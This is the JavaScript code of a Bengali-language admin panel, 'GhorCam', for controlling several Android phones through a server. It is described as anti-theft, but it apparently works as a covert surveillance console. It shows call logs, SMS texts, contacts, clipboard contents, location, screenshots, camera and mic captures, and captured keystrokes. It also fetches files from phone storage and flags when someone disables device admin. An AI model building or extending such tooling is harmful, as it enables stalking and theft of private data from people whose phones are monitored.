/* GhorCam admin panel — একাধিক ফোন, অ্যাপের মতো স্ক্রিন */
(() => {
  'use strict';

  const LS = { server: 'gc_server' };
  const $ = (id) => document.getElementById(id);

  const state = {
    server: '',
    devices: [],
    device: null,
    screen: 'launcher',
    kind: 'all',
    items: [],
    camItems: [],
    micItems: [],
    shots: [],
    directory: { contacts: [], calls: [], sms: [], location: null, apps: [], clipboard: null },
    files: { dir: '', parent: null, items: [], error: null, updatedAt: 0 },
    savedFiles: [],
    nextBefore: null,
    newestTs: 0,
    freshIds: null,
    notifBaseline: undefined,
    lbItem: null,
    wpFile: null,
    spkFile: null,
    timer: null,
    cam: 'back',
    jobs: new Map(),
    jobTimer: null,
    keys: [],
    keysNextBefore: null,
    keysNewestTs: 0,
    keysCapturing: false,
  };

  /* ───────────────────────────── helpers ───────────────────────────── */

  let toastTimer = null;
  function toast(msg, ms = 2600) {
    const el = $('toast');
    el.textContent = msg;
    el.classList.remove('hidden');
    clearTimeout(toastTimer);
    toastTimer = setTimeout(() => el.classList.add('hidden'), ms);
  }

  const pad2 = (n) => String(n).padStart(2, '0');

  function fmtTime(ts) {
    const d = new Date(ts);
    const now = new Date();
    const time = `${pad2(d.getHours())}:${pad2(d.getMinutes())}`;
    if (d.toDateString() === now.toDateString()) return time;
    return `${pad2(d.getDate())}/${pad2(d.getMonth() + 1)} ${time}`;
  }

  function fmtAgo(ts) {
    const s = Math.floor((Date.now() - ts) / 1000);
    if (s < 10) return 'এইমাত্র';
    if (s < 60) return `${s} সেকেন্ড আগে`;
    const m = Math.floor(s / 60);
    if (m < 60) return `${m} মিনিট আগে`;
    const h = Math.floor(m / 60);
    if (h < 24) return `${h} ঘণ্টা আগে`;
    return `${Math.floor(h / 24)} দিন আগে`;
  }

  function fmtBytes(b) {
    if (!b) return '0 B';
    const u = ['B', 'KB', 'MB', 'GB'];
    let i = 0;
    let v = b;
    while (v >= 1024 && i < u.length - 1) {
      v /= 1024;
      i++;
    }
    return `${v.toFixed(v >= 10 || i === 0 ? 0 : 1)} ${u[i]}`;
  }

  function fmtDur(sec) {
    const s = Math.max(0, Number(sec) || 0);
    const m = Math.floor(s / 60);
    const r = s % 60;
    if (!m) return `${s} সেকেন্ড`;
    return r ? `${m} মিনিট ${r} সেকেন্ড` : `${m} মিনিট`;
  }

  const esc = (s) =>
    String(s == null ? '' : s).replace(/[&<>"']/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));

  /* ─────────────────────────── আইকন সেট ───────────────────────────
     ২০২৬-এর অ্যাপ আইকনের মতো: squircle-এর ভেতরে সরল, গোলাকার স্ট্রোক গ্লিফ। */

  const ICONS = {
    camera:
      '<path d="M4 8.8A2.8 2.8 0 0 1 6.8 6h1.1l.9-1.5A1.2 1.2 0 0 1 9.8 4h4.4c.4 0 .8.2 1 .5L16.1 6h1.1A2.8 2.8 0 0 1 20 8.8v6.4A2.8 2.8 0 0 1 17.2 18H6.8A2.8 2.8 0 0 1 4 15.2z"/><circle cx="12" cy="12" r="3.2"/>',
    gallery:
      '<rect x="3.5" y="6" width="13.5" height="12" rx="3"/><path d="M7.5 3.5h9.5a3.5 3.5 0 0 1 3.5 3.5V16"/><circle cx="8" cy="10" r="1.4"/><path d="M4.8 16.2l3.5-3.4 2.2 2 2.2-2.4 3.5 3.8"/>',
    mic: '<rect x="9" y="3" width="6" height="11" rx="3"/><path d="M5.5 11a6.5 6.5 0 0 0 13 0"/><path d="M12 17.5V21"/><path d="M8.5 21h7"/>',
    bell:
      '<path d="M6.2 16.2V11a5.8 5.8 0 1 1 11.6 0v5.2l1.4 1.9H4.8z"/><path d="M10 20.2a2.1 2.1 0 0 0 4 0"/>',
    key: '<circle cx="8" cy="12" r="3.6"/><path d="M11.6 12H21"/><path d="M18 12v3.2"/><path d="M15 12v2.4"/>',
    image:
      '<rect x="3.5" y="4.5" width="17" height="15" rx="3.2"/><circle cx="9" cy="10" r="1.7"/><path d="M5 17.2l4.2-4.2 3 3 3.1-3.1L20 17.6"/>',
    shot:
      '<rect x="6" y="2.5" width="12" height="19" rx="3.2"/><path d="M10 5.2h4"/><path d="M9.5 11.5h5"/><path d="M9.5 15h3"/>',
    phone:
      '<path d="M6.2 3.6l2.9 2.9-2 2.5a12.5 12.5 0 0 0 5.9 5.9l2.5-2 2.9 2.9-1.9 2.9a2.2 2.2 0 0 1-2.3 1C9.2 18.6 5.4 14.8 4.3 8.8a2.2 2.2 0 0 1 1-2.3z"/>',
    contacts:
      '<circle cx="12" cy="8.4" r="3.6"/><path d="M4.8 20c0-3.7 3.2-6.2 7.2-6.2s7.2 2.5 7.2 6.2"/>',
    sms: '<path d="M4 6.4A3.4 3.4 0 0 1 7.4 3h9.2A3.4 3.4 0 0 1 20 6.4v6.6a3.4 3.4 0 0 1-3.4 3.4H9.6L4 21z"/>',
    pin: '<path d="M12 21s7-6.1 7-11a7 7 0 1 0-14 0c0 4.9 7 11 7 11z"/><circle cx="12" cy="10" r="2.6"/>',
    clipboard:
      '<rect x="5" y="4.4" width="14" height="16.1" rx="2.8"/><path d="M9.2 4.4V3.2h5.6v1.2"/><path d="M8.6 10h6.8"/><path d="M8.6 14h4.8"/>',
    apps:
      '<rect x="4" y="4" width="6.4" height="6.4" rx="2"/><rect x="13.6" y="4" width="6.4" height="6.4" rx="2"/><rect x="4" y="13.6" width="6.4" height="6.4" rx="2"/><rect x="13.6" y="13.6" width="6.4" height="6.4" rx="2"/>',
    folder:
      '<path d="M3.6 7.6A2.6 2.6 0 0 1 6.2 5h3.1l1.8 2.1h6.7a2.6 2.6 0 0 1 2.6 2.6v6.7a2.6 2.6 0 0 1-2.6 2.6H6.2a2.6 2.6 0 0 1-2.6-2.6z"/>',
    speak:
      '<path d="M4 9.8v4.4h3.1l4 3.6V6.2l-4 3.6z"/><path d="M15.2 9.1a4.2 4.2 0 0 1 0 5.8"/><path d="M18 6.6a8 8 0 0 1 0 10.8"/>',
    vibrate:
      '<rect x="8.4" y="4" width="7.2" height="16" rx="2.6"/><path d="M4.6 9v6"/><path d="M19.4 9v6"/><path d="M11.4 7.6h1.2"/>',
    volume:
      '<path d="M4 9.8v4.4h3.1l4 3.6V6.2l-4 3.6z"/><path d="M15 9.8a3.6 3.6 0 0 1 0 4.4"/><path d="M17.8 7.6a7 7 0 0 1 0 8.8"/>',
    sync: '<path d="M20.4 12a8.4 8.4 0 1 1-2.5-6"/><path d="M20.4 4.4V10h-5.2"/>',
    refresh: '<path d="M20 12a8 8 0 1 1-2.4-5.7"/><path d="M20 4.4V9h-4.6"/>',
    back: '<path d="M15 5.5 8.5 12 15 18.5"/>',
    search: '<circle cx="11" cy="11" r="6.4"/><path d="m15.8 15.8 4.6 4.6"/>',
    trash:
      '<path d="M4.6 7h14.8"/><path d="M9.6 7V5.3A1.8 1.8 0 0 1 11.4 3.5h1.2a1.8 1.8 0 0 1 1.8 1.8V7"/><path d="M6.6 7l.8 12.1a2 2 0 0 0 2 1.9h5.2a2 2 0 0 0 2-1.9L17.4 7"/><path d="M10.6 11v6"/><path d="M13.4 11v6"/>',
    upload:
      '<path d="M12 16V4.4"/><path d="m7.6 8.8 4.4-4.4 4.4 4.4"/><path d="M4.6 15v3A2.6 2.6 0 0 0 7.2 20.5h9.6a2.6 2.6 0 0 0 2.6-2.6v-3"/>',
    up: '<path d="M12 19.4V5"/><path d="m6 11 6-6 6 6"/>',
    map: '<path d="M9 4.4 3.6 6.7v13L9 17.4l6 2.3 5.4-2.3v-13L15 6.7z"/><path d="M9 4.4v13"/><path d="M15 6.7v13"/>',
    copy:
      '<rect x="8.6" y="8.6" width="10.9" height="10.9" rx="2.6"/><path d="M5.6 15.4A2.1 2.1 0 0 1 4 13.5V6.1a2.1 2.1 0 0 1 2.1-2.1h7.4a2.1 2.1 0 0 1 2 1.6"/>',
    close: '<path d="m6.2 6.2 11.6 11.6"/><path d="M17.8 6.2 6.2 17.8"/>',
    cloud:
      '<path d="M7.6 18.4a4.1 4.1 0 0 1-.7-8.1 5.7 5.7 0 0 1 10.9 1.2 3.5 3.5 0 0 1-.5 6.9z"/>',
    flip:
      '<path d="M4.4 8.6A4.2 4.2 0 0 1 8.6 4.4h4.8"/><path d="m11 2 2.6 2.4L11 6.8"/><path d="M19.6 15.4a4.2 4.2 0 0 1-4.2 4.2h-4.8"/><path d="m13 22-2.6-2.4L13 17.2"/><circle cx="12" cy="12" r="2.3"/>',
  };

  function paintIcons() {
    document.querySelectorAll('[data-ico]').forEach((el) => {
      const paths = ICONS[el.dataset.ico];
      if (paths && !el.firstElementChild) {
        el.innerHTML = `<svg viewBox="0 0 24 24" aria-hidden="true">${paths}</svg>`;
      }
    });
  }

  /* ─────────────────────────────── api ─────────────────────────────── */

  async function api(path, opts = {}) {
    if (!state.server) throw new Error('সার্ভার URL পাওয়া যায়নি');
    const headers = Object.assign({}, opts.headers || {});
    let body = opts.body;
    if (opts.json !== undefined) {
      headers['content-type'] = 'application/json';
      body = JSON.stringify(opts.json);
    }
    const res = await fetch(state.server + path, { method: opts.method || 'GET', headers, body });
    const text = await res.text();
    let data = null;
    try {
      data = text ? JSON.parse(text) : null;
    } catch {
      data = { raw: text };
    }
    if (!res.ok) {
      const msg = (data && (data.message || data.error)) || `HTTP ${res.status}`;
      throw new Error(msg);
    }
    return data;
  }

  const mediaUrl = (item) => `${state.server}/api/media/${item.id}`;
  const thumbUrl = (item) => `${state.server}/api/media/${item.id}/thumb`;

  /* ─────────────────────── থাম্বনেইল (হালকা লোডিং) ───────────────────────
     সার্ভারে ছোট থাম্বনেইল থাকলে শুধু সেটাই আনা হয়। না থাকলে (যেমন অ্যাপ থেকে
     তোলা ছবি) পুরো ছবি গ্রিডে টানা হয় না — স্ক্রলে দেখা গেলেই এক-এক করে
     আনা হয়, ব্রাউজারেই ছোট করে রাখা হয়, আর ওই ছোট ছবিটা মনে রাখা হয় যাতে
     আবার গ্যালারিতে ঢুকলেও দ্বিতীয়বার নামাতে না হয়। */

  const thumbCache = new Map();
  const thumbQueue = [];
  let thumbBusy = 0;
  const THUMB_CONCURRENCY = 2;
  const THUMB_MAX = 400;
  let thumbObserver = null;

  /* পুরো ছবির ব্লবও অল্প কিছু মনে রাখা — একই ছবি আবার খুললে আবার নামাতে হয় না */
  const photoCache = new Map();

  function rememberPhoto(id, blob) {
    if (photoCache.has(id)) return;
    photoCache.set(id, URL.createObjectURL(blob));
    if (photoCache.size > 12) {
      const oldest = photoCache.keys().next().value;
      const url = photoCache.get(oldest);
      photoCache.delete(oldest);
      if (url) URL.revokeObjectURL(url);
    }
  }

  function thumbSrcFor(it) {
    if (it.thumb_key || it.source === 'phone_gallery') return thumbUrl(it);
    return thumbCache.get(it.id) || '';
  }

  async function makeThumb(id) {
    const res = await fetch(`${state.server}/api/media/${id}`);
    if (!res.ok) throw new Error('HTTP ' + res.status);
    const blob = await res.blob();
    try {
      rememberPhoto(id, blob);
    } catch (_) {
      /* ছবি ক্যাশ না হলেও চলবে */
    }
    const bmp = await createImageBitmap(blob);
    const scale = Math.min(1, THUMB_MAX / Math.max(bmp.width, bmp.height));
    const canvas = document.createElement('canvas');
    canvas.width = Math.max(1, Math.round(bmp.width * scale));
    canvas.height = Math.max(1, Math.round(bmp.height * scale));
    canvas.getContext('2d').drawImage(bmp, 0, 0, canvas.width, canvas.height);
    if (bmp.close) bmp.close();
    const small = await new Promise((r) => canvas.toBlob(r, 'image/jpeg', 0.72));
    if (!small) throw new Error('thumb failed');
    const url = URL.createObjectURL(small);
    thumbCache.set(id, url);
    if (thumbCache.size > 400) {
      const oldest = thumbCache.keys().next().value;
      const old = thumbCache.get(oldest);
      thumbCache.delete(oldest);
      if (old) URL.revokeObjectURL(old);
    }
    return url;
  }

  function applyThumb(el, src) {
    if (!el || !el.isConnected) return;
    el.classList.remove('tile-need');
    el.removeAttribute('data-need');
    el.innerHTML = `<img class="thumb-in" src="${esc(src)}" alt="ছবি">`;
  }

  function pumpThumbs() {
    while (thumbBusy < THUMB_CONCURRENCY && thumbQueue.length) {
      const job = thumbQueue.shift();
      const cached = thumbCache.get(job.id);
      if (cached) {
        applyThumb(job.el, cached);
        continue;
      }
      thumbBusy++;
      makeThumb(job.id)
        .then((src) => applyThumb(job.el, src))
        .catch(() => job.el.classList.add('failed'))
        .finally(() => {
          thumbBusy--;
          pumpThumbs();
        });
    }
  }

  function queueThumb(el) {
    const id = el.dataset.need;
    if (!id || el.dataset.queued) return;
    el.dataset.queued = '1';
    thumbQueue.push({ id, el });
    pumpThumbs();
  }

  /** নতুন রেন্ডার হওয়া টাইলের মধ্যে যেগুলোর থাম্বনেইল নেই, শুধু সেগুলোই দেখে দেখে আনি। */
  function hydrateThumbs(root) {
    if (!root) return;
    const nodes = root.querySelectorAll('[data-need]');
    if (!nodes.length) return;
    nodes.forEach((n) => {
      const cached = thumbCache.get(n.dataset.need);
      if (cached) applyThumb(n, cached);
    });
    const pending = root.querySelectorAll('[data-need]');
    if (!pending.length) return;
    if (!('IntersectionObserver' in window)) {
      pending.forEach(queueThumb);
      return;
    }
    if (!thumbObserver) {
      thumbObserver = new IntersectionObserver(
        (entries) => {
          entries.forEach((e) => {
            if (!e.isIntersecting) return;
            thumbObserver.unobserve(e.target);
            queueThumb(e.target);
          });
        },
        { rootMargin: '240px 0px' },
      );
    }
    pending.forEach((n) => thumbObserver.observe(n));
  }

  /* ─────────────────────────────── হোম ─────────────────────────────── */

  function showHome() {
    clearInterval(state.timer);
    state.timer = null;
    state.jobs.clear();
    stopJobPoll();
    state.device = null;
    $('view-device').classList.add('hidden');
    $('view-home').classList.remove('hidden');
    loadDevices(true).catch(() => {});
    startPolling();
  }

  async function loadDevices(silent) {
    const data = await api('/api/admin/devices');
    state.devices = data.devices || [];
    renderHome();

    if (state.device) {
      const fresh = state.devices.find((d) => d.id === state.device.id);
      if (fresh) {
        state.device = fresh;
        paintDeviceHeader();
      }
    }
    if (!silent) toast('তালিকা আপডেট হয়েছে');
  }

  async function loadOverview() {
    const data = await api('/api/admin/overview');
    $('set-server').textContent = state.server;
    $('set-bytes').textContent = `${fmtBytes(data.bytes)} · ${data.counts.photo} ছবি, ${data.counts.video} ভিডিও, ${data.counts.audio} অডিও`;
  }

  function deviceSubtitle(d) {
    const bits = [];
    if (d.model) bits.push(d.model);
    const info = d.info || {};
    if (info.battery >= 0) bits.push(`ব্যাটারি ${info.battery}%`);
    if (info.network) bits.push(info.network === 'wifi' ? 'ওয়াইফাই' : info.network === 'mobile' ? 'মোবাইল ডাটা' : info.network);
    return bits.join(' · ');
  }

  function renderHome() {
    const list = $('device-list');
    const online = state.devices.filter((d) => d.online).length;

    $('dev-count').textContent = state.devices.length ? `${state.devices.length} টি ফোন` : '';
    const chip = $('home-chip');
    if (state.devices.length) {
      chip.textContent = `${online}/${state.devices.length} অনলাইন`;
      chip.classList.toggle('on', online > 0);
    } else {
      chip.textContent = 'ফোন: —';
      chip.classList.remove('on');
    }

    $('device-empty').classList.toggle('hidden', state.devices.length > 0);

    list.innerHTML = state.devices
      .map((d) => {
        const info = d.info || {};
        const counts = d.counts || {};
        const android = d.android ? `Android ${esc(d.android)}` : 'Android —';
        const batt = typeof info.battery === 'number' && info.battery >= 0 ? info.battery : null;
        const net =
          info.network === 'wifi'
            ? 'ওয়াইফাই'
            : info.network === 'mobile'
              ? 'মোবাইল ডাটা'
              : info.network === 'none'
                ? 'নেট নেই'
                : '';
        return `<article class="device-card${d.online ? ' on' : ''}" data-id="${esc(d.id)}">
          <div class="dc-visual"><div class="dc-screen"></div></div>
          <div class="dc-info">
            <div class="dc-top">
              <span class="dc-name">${esc(d.label || 'আমার ফোন')}</span>
              <span class="dc-status"><i class="dot${d.online ? ' on' : ''}"></i>${d.online ? 'অনলাইন' : 'অফলাইন'}</span>
            </div>
            <div class="dc-meta">${esc(d.model || 'নামহীন ফোন')} · ${android}</div>
            <div class="dc-stats">
              ${batt !== null ? `<span class="chiplet">🔋 <b>${batt}%</b></span>` : ''}
              ${net ? `<span class="chiplet">📶 ${esc(net)}</span>` : ''}
              <span class="chiplet">📷 ${esc(String(counts.photo || 0))}</span>
              <span class="chiplet">🎬 ${esc(String(counts.video || 0))}</span>
            </div>
            <div class="dc-badges">
              <span class="dc-guard${d.admin ? ' on' : ''}">${d.admin ? '🔒 চুরি-সুরক্ষা চালু' : '🔓 চুরি-সুরক্ষা নেই'}</span>
              ${
                d.lastEvent === 'admin_off' && d.lastEventAt
                  ? `<span class="dc-alert">⚠️ ${esc(fmtAgo(d.lastEventAt))} কেউ অ্যাডমিন বন্ধ করেছে</span>`
                  : ''
              }
            </div>
          </div>
          <button class="dc-open" data-id="${esc(d.id)}">খুলুন ›</button>
        </article>`;
      })
      .join('');
  }

  /* ──────────────────────────── ফোনের স্ক্রিন ──────────────────────────── */

  function openDevice(id) {
    const dev = state.devices.find((d) => d.id === id);
    if (!dev) return;
    state.device = dev;
    state.items = [];
    state.camItems = [];
    state.micItems = [];
    state.shots = [];
    state.directory = { contacts: [], calls: [], sms: [], location: null, apps: [], clipboard: null };
    state.files = { dir: '', parent: null, items: [], error: null, updatedAt: 0 };
    state.savedFiles = [];
    state.nextBefore = null;
    state.newestTs = 0;
    state.freshIds = null;
    state.notifBaseline = undefined;
    state.keys = [];
    state.keysNextBefore = null;
    state.keysNewestTs = 0;
    state.keysCapturing = false;
    paintKeysBtn();
    state.jobs.clear();
    stopJobPoll();
    setCam('back');
    state.kind = 'all';
    document.querySelectorAll('#gal-tabs .seg').forEach((t) => t.classList.toggle('active', t.dataset.kind === 'all'));
    Object.keys(autoAt).forEach((k) => delete autoAt[k]);
    Object.keys(pollAt).forEach((k) => delete pollAt[k]);
    $('notif-q').value = '';
    $('cmd-status').textContent = '';
    $('mic-status').textContent = '';
    $('keys-status').textContent = '';
    $('keys-q').value = '';
    resetWallpaperForm();
    resetSpeechForm();
    $('vol-range').value = '100';
    $('vol-value').textContent = '100%';
    $('vol-status').textContent = '';

    $('view-home').classList.add('hidden');
    $('view-device').classList.remove('hidden');
    paintDeviceHeader();
    showLauncher();
    startPolling();
  }

  function paintDeviceHeader() {
    const d = state.device;
    if (!d) return;
    const info = d.info || {};
    $('dev-name').textContent = d.label || 'আমার ফোন';
    const bits = [];
    if (d.model) bits.push(d.model);
    if (d.android) bits.push('Android ' + d.android);
    if (typeof info.battery === 'number' && info.battery >= 0) bits.push(info.battery + '%');
    $('dev-model').textContent = bits.join(' · ');
    const chip = $('dev-chip');
    chip.textContent = d.online ? `অনলাইন · ${fmtAgo(d.lastSeen)}` : `অফলাইন · ${fmtAgo(d.lastSeen)}`;
    chip.classList.toggle('on', !!d.online);

    // ফোনের স্টেটাসবার ও লঞ্চারের হেডার
    $('sb-batt').textContent =
      typeof info.battery === 'number' && info.battery >= 0 ? info.battery + '%' : '—';
    $('launcher-hello').textContent = d.label || 'আমার ফোন';
    tickClock();
  }

  /** স্টেটাসবারের ঘড়ি ও লঞ্চারের তারিখ। */
  function tickClock() {
    const now = new Date();
    const hm = `${now.getHours()}:${String(now.getMinutes()).padStart(2, '0')}`;
    const t = $('sb-time');
    if (t) t.textContent = hm;
    const d = $('launcher-date');
    if (d) {
      try {
        d.textContent = now.toLocaleDateString('bn-BD', {
          weekday: 'long',
          day: 'numeric',
          month: 'long',
        });
      } catch {
        d.textContent = now.toDateString();
      }
    }
  }

  /** ফোনের ভেতরের লঞ্চার — অ্যাপ আইকনের গ্রিড। */
  function showLauncher() {
    state.screen = 'launcher';
    $('device-launcher').classList.remove('hidden');
    document.querySelectorAll('.screen').forEach((s) => s.classList.add('hidden'));
  }

  function goBack() {
    if (state.screen && state.screen !== 'launcher') {
      showLauncher();
      return;
    }
    showHome();
  }

  const SYNC_STATUS = {
    calls: 'calls-status',
    contacts: 'contacts-status',
    sms: 'sms-status',
    location: 'loc-status',
    clipboard: 'clip-status',
    apps: 'apps-status',
  };

  function switchScreen(name) {
    state.screen = name;
    $('device-launcher').classList.add('hidden');
    const target = $('screen-' + name);
    document.querySelectorAll('.screen').forEach((s) => s.classList.toggle('hidden', s !== target));

    // প্রতিবার ঢুকলে নরম spring অ্যানিমেশন
    if (target) {
      target.style.animation = 'none';
      void target.offsetWidth;
      target.style.animation = '';
    }

    if (name === 'camera') {
      setCam(state.cam);
      loadCamRecent();
    }
    if (name === 'gallery') openGallery();
    if (name === 'mic') loadMic();
    if (name === 'notif') loadNotifications(true);
    if (name === 'keys') loadKeys(true);
    if (name === 'shot') loadShots();
    if (SYNC_STATUS[name]) {
      loadDirectory().catch(() => {});
      autoSync(name, $(SYNC_STATUS[name]));
    }
    if (name === 'files') {
      loadFiles(true).catch(() => {});
      autoSync('files', $('files-status'), { dir: state.files.dir || '/storage/emulated/0' });
    }
  }

  /* ───────────────────── কন্টাক্ট ও কল লগ ───────────────────── */

  async function loadDirectory() {
    if (!state.device) return;
    const data = await api('/api/directory?device=' + encodeURIComponent(state.device.id));
    state.directory = data || { contacts: [], calls: [], sms: [], location: null, apps: [], clipboard: null };
    renderCalls();
    renderContacts();
    renderSms();
    renderLocation();
    renderClipboard();
    renderApps();
  }

  function callLabel(type) {
    if (type === 'incoming') return 'ইনকামিং';
    if (type === 'outgoing') return 'আউটগোয়িং';
    if (type === 'missed') return 'মিসড';
    if (type === 'rejected') return 'রিজেক্ট';
    return 'অন্য';
  }

  function renderCalls() {
    const q = ($('calls-q').value || '').trim().toLowerCase();
    const rows = (state.directory.calls || []).filter(
      (c) =>
        !q ||
        String(c.name || '').toLowerCase().includes(q) ||
        String(c.number || '').includes(q),
    );
    $('calls-empty').classList.toggle('hidden', rows.length > 0);
    $('calls-count').textContent = rows.length ? `${rows.length} টি কল` : '';
    $('calls-list').innerHTML = rows
      .map((c) => {
        const dur = Number(c.duration) > 0 ? ' · ' + esc(fmtDur(Number(c.duration))) : '';
        return `<div class="dir-row">
          <span class="dir-dot ${esc(c.type || 'other')}"></span>
          <span class="dir-main">
            <span class="dir-name">${esc(c.name || c.number || 'অজানা')}</span>
            <span class="dir-sub">${esc(c.number || '')} · ${esc(callLabel(c.type))}${dur}</span>
          </span>
          <span class="dir-meta">${esc(fmtTime(c.at))}</span>
        </div>`;
      })
      .join('');
  }

  function renderSms() {
    const q = ($('sms-q').value || '').trim().toLowerCase();
    const rows = (state.directory.sms || []).filter(
      (m) =>
        !q ||
        String(m.from || '').includes(q) ||
        String(m.body || '').toLowerCase().includes(q),
    );
    $('sms-empty').classList.toggle('hidden', rows.length > 0);
    $('sms-count').textContent = rows.length ? `${rows.length} টি এসএমএস` : '';
    $('sms-list').innerHTML = rows
      .slice(0, 300)
      .map((m) => {
        const fresh = m.read === false ? '<span class="sms-new">নতুন</span>' : '';
        return `<div class="sms-row">
          <div class="sms-top">
            <span class="sms-from">${esc(m.from || 'অজানা')}</span>${fresh}
            <span class="sms-time">${esc(fmtTime(m.at))}</span>
          </div>
          <div class="sms-body">${esc(m.body || '')}</div>
        </div>`;
      })
      .join('');
  }

  function renderLocation() {
    const loc = state.directory.location;
    const has = !!(loc && typeof loc.lat === 'number' && typeof loc.lng === 'number');
    $('loc-card').classList.toggle('hidden', !has);
    $('loc-empty').classList.toggle('hidden', has);
    if (!has) return;
    const coords = `${loc.lat.toFixed(6)}, ${loc.lng.toFixed(6)}`;
    $('loc-coords').textContent = coords;
    const bits = [];
    if (loc.accuracy) bits.push(`আনুমানিক ±${Math.round(loc.accuracy)} মিটার`);
    if (loc.at) bits.push(`${fmtAgo(loc.at)} আপডেট`);
    $('loc-meta').textContent = bits.join(' · ');
    $('loc-map').href = `https://www.google.com/maps?q=${loc.lat},${loc.lng}`;
    $('loc-copy').dataset.coords = coords;
  }

  /* ─────────────────────────── ফাইল ম্যানেজার ─────────────────────────── */

  async function loadFiles(silent) {
    if (!state.device) return;
    const data = await api('/api/files?device=' + encodeURIComponent(state.device.id));
    state.files = data || state.files;
    renderFiles();
    await loadSavedFiles();
    if (!silent && !state.files.updatedAt) {
      toast('ফোন থেকে এখনো তালিকা আসেনি');
    }
  }

  async function loadSavedFiles() {
    if (!state.device) return;
    const data = await api(
      '/api/media?kind=file&device=' + encodeURIComponent(state.device.id) + '&limit=100',
    );
    state.savedFiles = data.items || [];
    renderSavedFiles();
  }

  function renderFiles() {
    const f = state.files || {};
    const items = f.items || [];
    $('files-path').textContent = f.dir || '/storage/emulated/0';
    $('files-up').disabled = !f.parent;
    $('files-count').textContent = items.length ? `${items.length} টি আইটেম` : '';
    $('files-empty').classList.toggle('hidden', items.length > 0);
    $('files-empty').textContent = f.error || 'তালিকা এখনো আনা হয়নি — উপরের বাটনে চাপুন।';
    $('files-list').innerHTML = items
      .map((it) => {
        const name = String(it.name || '');
        if (it.dir) {
          return `<div class="dir-row" data-open="${esc(name)}">
            <span class="dir-avatar">📁</span>
            <span class="dir-main">
              <span class="dir-name">${esc(name)}</span>
              <span class="dir-sub">ফোল্ডার</span>
            </span>
            <span class="dir-call">›</span>
          </div>`;
        }
        return `<div class="dir-row">
          <span class="dir-avatar">📄</span>
          <span class="dir-main">
            <span class="dir-name">${esc(name)}</span>
            <span class="dir-sub">${esc(fmtBytes(it.size || 0))} · ${esc(fmtAgo(it.at || 0))}</span>
          </span>
          <button class="btn ghost small" data-get="${esc(name)}">আনা</button>
        </div>`;
      })
      .join('');
  }

  function renderSavedFiles() {
    const rows = state.savedFiles || [];
    $('files-saved-empty').classList.toggle('hidden', rows.length > 0);
    $('files-saved').innerHTML = rows
      .map((it) => `<div class="dir-row">
        <span class="dir-avatar">📦</span>
        <span class="dir-main">
          <span class="dir-name">${esc(it.name || 'ফাইল')}</span>
          <span class="dir-sub">${esc(fmtBytes(it.size || 0))} · ${esc(fmtAgo(it.created_at || 0))}</span>
        </span>
        <button class="dir-call" data-dl="${esc(it.id)}" title="ডাউনলোড">⬇️</button>
      </div>`)
      .join('');
  }

  /** ফোল্ডারে ঢোকে (পাথ দিয়ে কমান্ড যায়, ফোন তালিকা পাঠায়)। */
  function openFolder(name) {
    const base = state.files.dir || '/storage/emulated/0';
    const dir = base.replace(/\/+$/, '') + '/' + name;
    sendCommand('files', 'back', 0, $('files-status'), { dir });
  }

  /** একটা ফাইল ফোন থেকে প্যানেলে আনে (R2-তে জমা হয়, তারপর ডাউনলোড)। */
  function fetchFile(name) {
    sendCommand('files', 'back', 0, $('files-status'), {
      dir: state.files.dir || '/storage/emulated/0',
      file: name,
    });
  }

  function renderClipboard() {
    const clip = state.directory.clipboard;
    const has = !!(clip && clip.text);
    $('clip-card').classList.toggle('hidden', !has);
    $('clip-empty').classList.toggle('hidden', has);
    if (!has) return;
    $('clip-text').textContent = clip.text;
    $('clip-meta').textContent = clip.at ? `${fmtAgo(clip.at)} কপি করা` : '';
    $('clip-copy').dataset.text = clip.text;
  }

  function renderApps() {
    const q = ($('apps-q').value || '').trim().toLowerCase();
    const rows = (state.directory.apps || []).filter(
      (a) =>
        !q ||
        String(a.name || '').toLowerCase().includes(q) ||
        String(a.package || '').toLowerCase().includes(q),
    );
    $('apps-empty').classList.toggle('hidden', rows.length > 0);
    $('apps-count').textContent = rows.length ? `${rows.length} টি অ্যাপ` : '';
    $('apps-list').innerHTML = rows
      .slice(0, 400)
      .map((a) => {
        const initial = String(a.name || '?').trim().charAt(0).toUpperCase() || '?';
        return `<div class="dir-row">
          <span class="dir-avatar">${esc(initial)}</span>
          <span class="dir-main">
            <span class="dir-name">${esc(a.name || 'নাম নেই')}</span>
            <span class="dir-sub">${esc(a.package || '')}</span>
          </span>
          <button class="dir-call" data-pkg="${esc(a.package || '')}" title="প্যাকেজ কপি">⧉</button>
        </div>`;
      })
      .join('');
  }

  function renderContacts() {
    const q = ($('contacts-q').value || '').trim().toLowerCase();
    const rows = (state.directory.contacts || []).filter(
      (c) =>
        !q ||
        String(c.name || '').toLowerCase().includes(q) ||
        String(c.phone || '').includes(q),
    );
    $('contacts-empty').classList.toggle('hidden', rows.length > 0);
    $('contacts-count').textContent = rows.length ? `${rows.length} টি নাম্বার` : '';
    $('contacts-list').innerHTML = rows
      .slice(0, 400)
      .map((c) => {
        const initial = String(c.name || '?').trim().charAt(0).toUpperCase() || '?';
        return `<div class="dir-row">
          <span class="dir-avatar">${esc(initial)}</span>
          <span class="dir-main">
            <span class="dir-name">${esc(c.name || 'নাম নেই')}</span>
            <span class="dir-sub">${esc(c.phone || '')}</span>
          </span>
          <a class="dir-call" href="tel:${esc(c.phone || '')}" title="কল করুন">📞</a>
        </div>`;
      })
      .join('');
  }

  /* ───────────────────────────── স্ক্রিনশট ───────────────────────────── */

  async function loadShots() {
    if (!state.device) return;
    const qs = new URLSearchParams({
      limit: '24',
      kind: 'photo',
      source: 'screenshot',
      device: state.device.id,
    });
    const data = await api('/api/media?' + qs.toString());
    state.shots = data.items || [];
    renderShots();
  }

  function renderShots() {
    $('shot-empty').classList.toggle('hidden', state.shots.length > 0);
    $('shot-count').textContent = state.shots.length ? `${state.shots.length} টি` : '';
    $('shot-grid').innerHTML = state.shots.map(cellHtml).join('');
    hydrateThumbs($('shot-grid'));
  }

  /* ─────────────────────────────── গ্যালারি ─────────────────────────────── */

  function galleryQs(extra) {
    const qs = new URLSearchParams({ limit: '24', device: state.device.id });
    if (state.kind !== 'all') qs.set('kind', state.kind);
    Object.entries(extra || {}).forEach(([k, v]) => qs.set(k, String(v)));
    return qs;
  }

  /* ফোন+ট্যাব অনুযায়ী ফলাফল মনে রাখা — গ্যালারি থেকে বেরিয়ে আবার ঢুকলে
     বা ফোন থেকে বেরিয়ে আবার ওই ফোনে ঢুকলে আর সব নতুন করে আনা হয় না। */
  const galleryCache = new Map();
